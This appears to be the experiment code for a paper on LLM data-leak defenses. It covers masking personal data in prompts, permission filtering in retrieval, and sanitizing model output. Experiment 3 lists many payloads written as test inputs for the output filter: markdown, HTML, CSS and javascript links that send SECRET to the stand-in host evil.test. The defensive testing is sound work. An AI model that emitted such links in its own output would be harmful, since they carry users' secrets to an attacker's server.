"""Experiments for "Safe to Paste?" (paper version). Synthetic data only. Python 3, numpy, markdown.
Run: python3 experiments.py    Seeds are fixed, so the numbers repeat."""
import re, random, json, sys
import numpy as np
from html.parser import HTMLParser
from urllib.parse import urlsplit
import markdown
OUT = {}

# ---------- Experiment 1: masking before the prompt leaves ----------
RULES = [("EMAIL", r"[\w.+-]+@[\w-]+\.[\w.-]*\w"), ("TOKEN", r"\b(?:sk|ghp|xoxb|AKIA)[\w-]{12,}"),
         ("CARD", r"\b\d(?:[ -]?\d){12,15}\b"), ("IP", r"\b(?:\d{1,3}\.){3}\d{1,3}\b")]
PHONE = r"(?<![\w.])\+\d{1,3}[ -]?\d{2,4}(?:[ -]?\d{2,4}){2,3}\b"

def luhn(s):
    d = [int(c) for c in s if c.isdigit()][::-1]
    return sum(sum(divmod(2 * x, 10)) if i % 2 else x for i, x in enumerate(d)) % 10 == 0

def mask_a(t, known=()):
    for lab, p in RULES: t = re.sub(p, f"<{lab}>", t)
    return t

def mask_b(t, known=()):
    for lab, p in RULES:
        ok = {"CARD": luhn, "IP": lambda s: all(int(x) < 256 for x in s.split("."))}.get(lab, lambda s: True)
        t = re.sub(p, lambda m: f"<{lab}>" if ok(m.group()) else m.group(), t)
    t = re.sub(PHONE, "<PHONE>", t)
    for name in known:                       # names on the record being discussed
        for part in [name] + [w for w in name.split() if len(w) > 2]:
            t = re.sub(rf"\b{re.escape(part)}\b", "<NAME>", t, flags=re.I)
    return t

def corpus(n, r):
    F = "Maria Daniel Aisha Tomas Wei Fatima Lucas Ingrid Kofi Priya Omar Elena Jonas Sofia Mateo Yuki".split()
    L = "Lopez Okafor Lindqvist Rahman Novak Tanaka Costa Mensah Weber Haddad Silva Petrov Kaur Moreau".split()
    rows = []
    def card():
        d = [4] + [r.randrange(10) for _ in range(14)]
        for c in range(10):
            if luhn("".join(map(str, d + [c]))): d = d + [c]; break
        s = "".join(map(str, d)); return s if r.random() < .5 else " ".join(s[i:i+4] for i in range(0, 16, 4))
    for _ in range(n):
        f, l = r.choice(F), r.choice(L); full = f"{f} {l}"
        e = f"{f}.{l}@example.com".lower(); e_text = e if r.random() < .9 else e.replace("@", " at ").replace(".com", " dot com")
        v = r.random(); nm = full if v < .55 else f if v < .75 else full.lower() if v < .85 else f"{f[0]}. {l}" if v < .93 else full[:2] + full[3:]
        ph = f"+{r.choice([44,49,91,254,55])} {r.randrange(200,999)} {r.randrange(100,999)} {r.randrange(1000,9999)}"
        tk = r.choice(["sk-", "ghp_", "xoxb-", "AKIA", "key_live_"]) + "".join(r.choice("ABCDEFGHJKabcdefghjk23456789") for _ in range(20))
        ip = ".".join(str(r.randrange(1, 255)) for _ in range(4)); cd = card()
        k = r.randrange(6)
        T = [(f"Customer {nm} wrote from {e_text} about a late delivery.", [("NAME", nm), ("EMAIL", e_text)]),
             (f"ERROR login user={e_text} ip={ip} retry 3", [("EMAIL", e_text), ("IP", ip)]),
             (f"Please refund {nm}, card {cd}, call {ph}.", [("NAME", nm), ("CARD", cd), ("PHONE", ph)]),
             (f"The job fails with token {tk} on host {ip}.", [("TOKEN", tk), ("IP", ip)]),
             (f"{nm} asked us to ring {ph} before noon.", [("NAME", nm), ("PHONE", ph)]),
             (f"Shipment {r.randrange(10**13,10**14)} uses release 10.{r.randrange(300,999)}.{r.randrange(1,40)}.{r.randrange(1,40)} of the scanner.", [])]
        rows.append((T[k][0], T[k][1], full))
    return rows

def removed(val, out, lab=""):
    """Strict: no piece of the value with three or more characters may survive.
    For an email, the domain or the full local part surviving counts as a miss."""
    if lab == "EMAIL": return "example" not in out and val.split("@")[0].split(" at ")[0] not in out
    left = re.sub(r"<[A-Z]+>", " ", out)
    parts = [p for p in re.split(r"[^\w]+", val) if len(p) >= 3 and p.lower() not in ("dot", "com")]
    return not any(re.search(rf"(?<!\w){re.escape(p)}(?!\w)", left, re.I) for p in parts)

def exp1():
    rows = corpus(6000, random.Random(7)); res = {}
    for name, fn in (("patterns", mask_a), ("layered", mask_b)):
        hit, tot, fp, clean = {}, {}, 0, 0
        for text, ents, full in rows:
            out = fn(text, [full])
            for lab, val in ents:
                tot[lab] = tot.get(lab, 0) + 1; hit[lab] = hit.get(lab, 0) + removed(val, out, lab)
            if not ents: clean += 1; fp += out != text
        res[name] = {l: [hit[l], tot[l], round(100 * hit[l] / tot[l], 1)] for l in sorted(tot)}
        res[name]["ALL"] = [sum(hit.values()), sum(tot.values()), round(100 * sum(hit.values()) / sum(tot.values()), 1)]
        res[name]["changed_clean"] = [fp, clean, round(100 * fp / clean, 1)]
        withs = [(fn(t, [full]), ents) for t, ents, full in rows if ents]
        leak = sum(any(not removed(v, o, l) for l, v in ents) for o, ents in withs)
        res[name]["messages_leaking"] = [leak, len(withs), round(100 * leak / len(withs), 1)]
    # Breakdown: the layered rules when the customer record is not available
    hit = tot = 0
    for text, ents, full in rows:
        out = mask_b(text, [])
        for lab, val in ents: tot += 1; hit += removed(val, out, lab)
    res["layered_no_record"] = [hit, tot, round(100 * hit / tot, 1)]
    OUT["exp1"] = res

# ---------- Experiment 2: permission filter before or after the search ----------
def exp2(N=20000, d=64, topics=50, Q=4000, k=10):
    g = np.random.default_rng(7)
    cen = g.normal(size=(topics, d)); cen /= np.linalg.norm(cen, axis=1, keepdims=True)
    top = g.integers(topics, size=N); X = cen[top] + .09 * g.normal(size=(N, d)); X /= np.linalg.norm(X, axis=1, keepdims=True)
    res = []
    for s in (.5, .2, .1, .05, .02, .01):
        acc = {"post10": [], "post50": [], "post200": [], "pre": []}; forb = []; rec = []
        for _ in range(Q):
            q = cen[g.integers(topics)] + .09 * g.normal(size=d); q /= np.linalg.norm(q)
            allow = g.random(N) < s; sc = X @ q
            order = np.argpartition(-sc, 200)[:200]; order = order[np.argsort(-sc[order])]
            for c in (10, 50, 200): acc[f"post{c}"].append(min(k, int(allow[order[:c]].sum())))
            acc["pre"].append(min(k, int(allow.sum()))); forb.append(int((~allow[order[:50]]).sum()))
        res.append([s] + [round(float(np.mean(acc[m])), 2) for m in ("post10", "post50", "post200", "pre")] + [round(float(np.mean(forb)), 1), round(100*float(np.mean(np.array(acc["post10"]) == 0)), 1)])
    OUT["exp2"] = res

# ---------- Experiment 3: closing the exits in model output ----------
HOSTS = {"docs.kestrel.example", "tickets.kestrel.example"}
LINK = re.compile(r"(!?)\[([^\]]*)\]\(\s*<?([^)\s>]+)[^)]*\)")
BARE = re.compile(r"(?<!\()https?://[^\s)>\]]+", re.I)
def allowed(url):
    try: u = urlsplit(url)
    except ValueError: return False
    return u.scheme == "https" and u.hostname in HOSTS and not u.username
def pattern_filter(text):
    def fix(m):
        bang, label, url = m.groups()
        if bang: return f"[image removed: {label}]"
        return m.group(0) if allowed(url) else f"{label} (link removed)"
    text = LINK.sub(fix, text)
    return BARE.sub(lambda m: m.group(0) if allowed(m.group(0)) else "(link removed)", text)
class Clean(HTMLParser):
    """Rebuild the rendered page from an allow list of tags. Links survive only to listed hosts."""
    KEEP = {"p", "em", "strong", "code", "pre", "ul", "ol", "li", "blockquote", "h1", "h2", "h3"}
    def __init__(s): super().__init__(convert_charrefs=True); s.o = []; s.a = []
    def handle_starttag(s, t, a):
        a = dict(a)
        if t == "a":
            ok = allowed(a.get("href") or ""); s.a.append(ok)
            if ok: s.o.append('<a rel="noreferrer" href="%s">' % a["href"].replace('"', "%22"))
        elif t in s.KEEP: s.o.append(f"<{t}>")
    def handle_endtag(s, t):
        if t == "a":
            if s.a and s.a.pop(): s.o.append("</a>")
        elif t in s.KEEP: s.o.append(f"</{t}>")
    def handle_data(s, x): s.o.append(x.replace("&", "&amp;").replace("<", "&lt;").replace(">", "&gt;"))
def tree_filter(text):
    c = Clean(); c.feed(markdown.markdown(text)); c.close(); return "".join(c.o)
class Exits(HTMLParser):
    def __init__(s): super().__init__(); s.bad = []
    def handle_starttag(s, t, a):
        for n, v in a:
            if n in ("href", "src", "srcset", "action", "poster", "data", "background") and v and not v.startswith("#") and not allowed(v): s.bad.append((t, n, v))
            if n == "style" and v and "url(" in v: s.bad.append((t, n, v))
def exits(html): e = Exits(); e.feed(html); return e.bad
E = "https://evil.test/c?d=SECRET"
ATTACKS = [("inline image", f"![x]({E})"), ("inline link", f"[open]({E})"), ("bare address", f"See {E}"), ("angle-bracket link", f"<{E}>"),
 ("reference link", f"[open][1]\n\n[1]: {E}"), ("reference image", f"![x][1]\n\n[1]: {E}"), ("reference, no scheme", "![x][1]\n\n[1]: //evil.test/c?d=SECRET"),
 ("no scheme, inline image", "![x](//evil.test/c?d=SECRET)"), ("no scheme, inline link", "[open](//evil.test/c?d=SECRET)"),
 ("raw HTML image", f'<img src="{E}">'), ("raw HTML image, no scheme", '<img src="//evil.test/c?d=SECRET">'), ("raw HTML link, no scheme", '<a href="//evil.test/c?d=SECRET">open</a>'),
 ("HTML srcset", '<img srcset="//evil.test/c?d=SECRET 1x">'), ("CSS background", '<div style="background:url(//evil.test/c?d=SECRET)">hi</div>'), ("HTML form", '<form action="//evil.test/c"><input name="d" value="SECRET"></form>'),
 ("look-alike host", "[open](https://docs.kestrel.example.evil.test/?d=SECRET)"), ("user part in host", "[open](https://docs.kestrel.example@evil.test/?d=SECRET)"), ("plain http", "[open](http://docs.kestrel.example/?d=SECRET)"),
 ("upper-case scheme", "![x](HTTPS://evil.test/c?d=SECRET)"), ("title text", f'![x]({E} "note")'), ("bracket in label", f"[a [b] c]({E})"), ("parenthesis in address", "[open](https://evil.test/a(b)?d=SECRET)"),
 ("mail link", "[write](mailto:a@evil.test?body=SECRET)"), ("script address", "[open](javascript:fetch('//evil.test'))")]
GOOD = ["See [the handbook](https://docs.kestrel.example/customs) for details.", "Ticket: [4127](https://tickets.kestrel.example/4127)", "Use **30 days** and `retry=3`.", "1. Check the order\n2. Reply", "Docs: <https://docs.kestrel.example/a>"]
def exp3():
    rows = []
    for n, t in ATTACKS: rows.append([n, bool(exits(markdown.markdown(t))), bool(exits(markdown.markdown(pattern_filter(t)))), bool(exits(tree_filter(t)))])
    g = [[markdown.markdown(t).count("<a "), markdown.markdown(pattern_filter(t)).count("<a "), tree_filter(t).count("<a ")] for t in GOOD]
    OUT["exp3"] = {"rows": rows, "open": [sum(r[i] for r in rows) for i in (1, 2, 3)], "n": len(rows), "good_links": np.array(g).sum(0).tolist()}

if __name__ == "__main__":
    exp1(); exp2(); exp3()
    json.dump(OUT, open("results.json", "w"), indent=1)
    for k, v in OUT["exp1"].items(): print(k, v)
    print("share allowed | post10 post50 post200 pre | forbidden read of 50 | % queries with nothing (post10)")
    for r in OUT["exp2"]: print(r)
    print({k: v for k, v in OUT["exp3"].items() if k != "rows"})
    for r in OUT["exp3"]["rows"]: print(r)